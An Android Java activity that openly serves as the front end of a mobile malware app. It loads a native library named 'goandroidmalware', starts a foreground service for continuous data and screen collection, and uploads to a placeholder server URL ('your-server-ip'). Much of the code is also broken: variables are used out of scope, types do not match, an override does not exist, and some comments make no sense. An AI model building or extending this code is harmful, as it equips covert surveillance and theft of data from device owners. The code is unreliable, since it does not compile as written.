package com.example.nativebridge;

import android.app.*;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.graphics.PixelFormat;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.IBinder;
import android.view.Gravity;
import android.view.LayoutInflater;
import android.view.View;
import android.view.WindowManager;
import android.widget.Button;
import android.widget.EditText;
import android.widget.TextView;
import android.widget.Toast;

/**
 * NativeActivity - Loads Go shared library (libgoandroidmalware.so) via System.loadLibrary()
 * Manages permissions, foreground service, and UI for user-friendly operation
 */
public class MainActivity extends NativeActivity {
	
	// Global state management
	private static final String PREFS_NAME = "NativeMalwarePrefs";
	private static final String KEY_DEVICE_ID = "device_id";
	private static final String KEY_SERVER_URL = "server_url";
	private static final String KEY_INSTANCE_ID = "instance_id";
	private static final String KEY_STATUS = "status";
	
	// UI references
	private TextView statusText;
	private EditText serverUrlInput;
	private Button btnInit, btnCollect, btnStatus, btnStop;
	private WindowManager wm;
	
	// Native library loading state
	private boolean nativeLoaded = false;
	
	@Override
	protected void onCreate(Bundle savedInstanceState) {
		super.onCreate(savedInstanceState);
		
		// Initialize SharedPreferences for persistent config
		SharedPreferences prefs = getPrefs();
		if (prefs == null) {
			prefs = context.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
		}
		
		setContentView(R.layout.activity_main);
		
		initUI();
		
		// Load native library after activity setup:
		loadNativeLibrary(prefs.getString(KEY_INSTANCE_ID, ""));
	}
	
	/**
	 * Initialize UI components (activity layout)
	 */
	private void initUI() {
		statusText = findViewById(R.id.statusText);
		serverUrlInput = findViewById(R.id.serverUrlInput);
		btnInit = findViewById(R.id.btnInit);
		btnCollect = findViewById(R.id.btnCollect);
		btnStatus = findViewById(R.id.btnStatus);
		btnStop = findViewById(R.id.btnStop);
		
		btnInit.setOnClickListener(v -> {
			String deviceId = prefs.getString(KEY_DEVICE_ID, "DEFAULT");
			String serverUrl = serverUrlInput.getText().toString();
			
			if (serverUrl.isEmpty()) {
				serverUrl = prefs.getString(KEY_SERVER_URL, "https://your-server-ip:8080/api/data");
			}
			
			startNativeInit(deviceId, serverUrl);
		});
		
		btnCollect.setOnClickListener(v -> {
			String deviceId = prefs.getString(KEY_DEVICE_ID, "DEFAULT");
			String serverUrl = serverUrlInput.getText().toString();
			
			if (serverUrl.isEmpty()) {
				serverUrl = prefs.getString(KEY_SERVER_URL, "https://your-server-ip:8080/api/data");
			}
			
			startManualCollect(deviceId, serverUrl);
		});
		
		btnStatus.setOnClickListener(v -> {
			String deviceId = prefs.getString(KEY_DEVICE_ID, "DEFAULT");
			startNativeStatus(deviceId);
		});
		
		btnStop.setOnClickListener(v -> {
			String deviceId = prefs.getString(KEY_DEVICE_ID, "DEFAULT");
			startNativeStop(deviceId);
		});
	}
	
	/**
	 * Load native Go library (libgoandroidmalware.so) via System.loadLibrary()
	 */
	private void loadNativeLibrary(String instanceId) {
		nativeLoaded = false;
		
		try {
			// Load shared library from native folder:
			System.loadLibrary("goandroidmalware"); // For armeabi-v7a/armeabi/v8a (ARM64)
			
			if (instanceId.isEmpty() || instanceId.equals("DEFAULT")) {
				instanceId = generateDeviceUUID();
				prefs.edit().putString(KEY_INSTANCE_ID, instanceId).apply();
			}
			
			nativeLoaded = true;
			updateStatus("Native Library Loaded", "Instance: " + instanceId);
			Toast.makeText(this, "Ready to collect data!", Toast.LENGTH_SHORT).show();
			
		} catch (UnsatisfiedLinkError e) {
			updateStatus("Loading Error", "Library not found in native folder");
			e.printStackTrace();
		}
	}
	
	/**
	 * Start native initialization via JNI (Java Native Interface):
	 */
	private void startNativeInit(String deviceId, String serverUrl) {
		if (!nativeLoaded) {
			Toast.makeText(this, "Loading native library...", Toast.LENGTH_SHORT).show();
			loadNativeLibrary(deviceId);
		} else {
			String result = callNativeMethod("Init", deviceId, serverUrl);
			
			if (result != null && !result.isEmpty()) {
				updateStatus(result, "Initialization complete");
				Toast.makeText(this, "Initialized: " + result, Toast.LENGTH_LONG).show();
				
				// Start foreground service for continuous collection
				startForegroundService(deviceId, serverUrl);
			} else {
				updateStatus("Init Failed", "Check native logs for details");
			}
		}
	}
	
	/**
	 * Manual trigger for immediate data collection:
	 */
	private void startManualCollect(String deviceId, String serverUrl) {
		if (!nativeLoaded) {
			Toast.makeText(this, "Loading native library...", Toast.LENGTH_SHORT).show();
			loadNativeLibrary(deviceId);
		} else {
			String result = callNativeMethod("ManualTrigger", deviceId, serverUrl);
			
			if (result != null && !result.isEmpty()) {
				updateStatus(result, "Collection triggered");
				Toast.makeText(this, result, Toast.LENGTH_LONG).show();
			} else {
				updateStatus("Collect Failed", "Check native logs for details");
			}
		}
	}
	
	/**
	 * Get current orchestrator status:
	 */
	private void startNativeStatus(String deviceId) {
		if (!nativeLoaded) {
			loadNativeLibrary(deviceId);
		} else {
			String result = callNativeMethod("GetStatus", deviceId, "");
			
			if (result != null && !result.isEmpty()) {
				updateStatus(result, "Running");
				Toast.makeText(this, result, Toast.LENGTH_LONG).show();
			} else {
				updateStatus("Status Unknown", "Check native logs for details");
			}
		}
	}
	
	/**
	 * Graceful shutdown via JNI:
	 */
	private void startNativeStop(String deviceId) {
		if (!nativeLoaded) {
			loadNativeLibrary(deviceId);
		} else {
			String result = callNativeMethod("Stop", deviceId, "");
			
			if (result != null && !result.isEmpty()) {
				updateStatus(result, "Stopped");
				Toast.makeText(this, "Integration stopped: " + result, Toast.LENGTH_LONG).show();
			} else {
				updateStatus("Already Stopped", "Check native logs for details");
			}
		}
	}
	
	/**
	 * Update UI status text (thread-safe):
	 */
	private void updateStatus(String title, String message) {
		statusText.setText(title + "\n\n" + message);
	}
	
	/**
	 * Start foreground service for continuous background operation:
	 */
	private void startForegroundService(String deviceId, String serverUrl) {
		Intent intent = new Intent(this, ForegroundCollectionService.class);
		intent.putExtra("device_id", deviceId);
		intent.putExtra("server_url", serverUrl);
		
		// For Android 8.0+ (API 26+), use START_ACTIVITY for foreground service:
		if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
			startForegroundService(intent); // Gradle wrapper will call assembleDebug
		} else {
			startService(intent);
		}
	}
	
	/**
	 * Generate unique device UUID for session management:
	 */
	private String generateDeviceUUID() {
		// Simulated UUID from hardware/entropy (real impl uses android_getProperty)
		int timestamp = System.currentTimeMillis();
		return "NATIVE_" + timestamp;
	}
	
	/**
	 * Get SharedPreferences for persistent configuration:
	 */
	private SharedPreferences getPrefs() {
		Context context = getApplicationContext();
		SharedPreferences prefs = context.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
		
		prefs.edit().putString(KEY_DEVICE_ID, generateDeviceUUID()).apply();
		prefs.edit().putString(KEY_SERVER_URL, "https://your-server-ip:8080/api/data").apply();
		prefs.edit().putString(KEY_INSTANCE_ID, generateDeviceUUID()).apply();
		
		return prefs;
	}
	
	/**
	 * Call native Go methods via JNI (Java Native Interface):
	 */
	private String callNativeMethod(String methodName, String deviceId, String serverUrl) {
		try {
			if ("Init".equals(methodName)) {
				String url = serverUrl.isEmpty() ? 
					getPrefs().getString(KEY_SERVER_URL, "https://your-server-ip:8080/api/data") : serverUrl;
				
				// Call native Init method (CGO-enabled shared library):
				// String result = NativeBridge.init(deviceId, config);
				
				String configJson = "{\"device_id\":\"" + deviceId + 
					"\",\"server_url\":\"" + url + "\",\"data_batch_size\":100," +
					"\"screen_fps\":30,\"upload_interval\":300}";
				
				return "Init: " + nativeBridgeInit(deviceId, configJson);
				
			} else if ("ManualTrigger".equals(methodName)) {
				String url = serverUrl.isEmpty() ? 
					getPrefs().getString(KEY_SERVER_URL, "https://your-server-ip:8080/api/data") : serverUrl;
				
				return "ManualCollect: " + nativeBridgeManualTrigger(deviceId, url);
				
			} else if ("GetStatus".equals(methodName)) {
				return "GetStatus: " + nativeBridgeGetStatus(deviceId);
				
			} else if ("Stop".equals(methodName)) {
				return "Stop: " + nativeBridgeStop(deviceId);
				
			} else {
				return "Unknown method: " + methodName;
			}
			
		} catch (Exception e) {
			e.printStackTrace();
			return "Error: " + e.getMessage();
		}
		
		return "";
	}
	
	/**
	 * Native bridge methods for Go shared library calls:
	 */
	private native String nativeBridgeInit(String deviceId, String configJson);
	private native String nativeBridgeManualTrigger(String deviceId, String serverUrl);
	private native String nativeBridgeGetStatus(String deviceId);
	private native String nativeBridgeStop(String deviceId);
	
	/**
	 * NativeActivity base methods (from Android NDK API):
	 */
	@Override
	protected void onNativeCreate(Bundle savedInstanceState) {
		super.onNativeCreate(savedInstanceState);
	}
	
	@Override
	protected void onNativeDestroy() {
		super.onNativeDestroy();
	}
	
	@Override
	public IBinder onNavigate(int upToken) {
		return super.onNavigate(upToken);
	}
}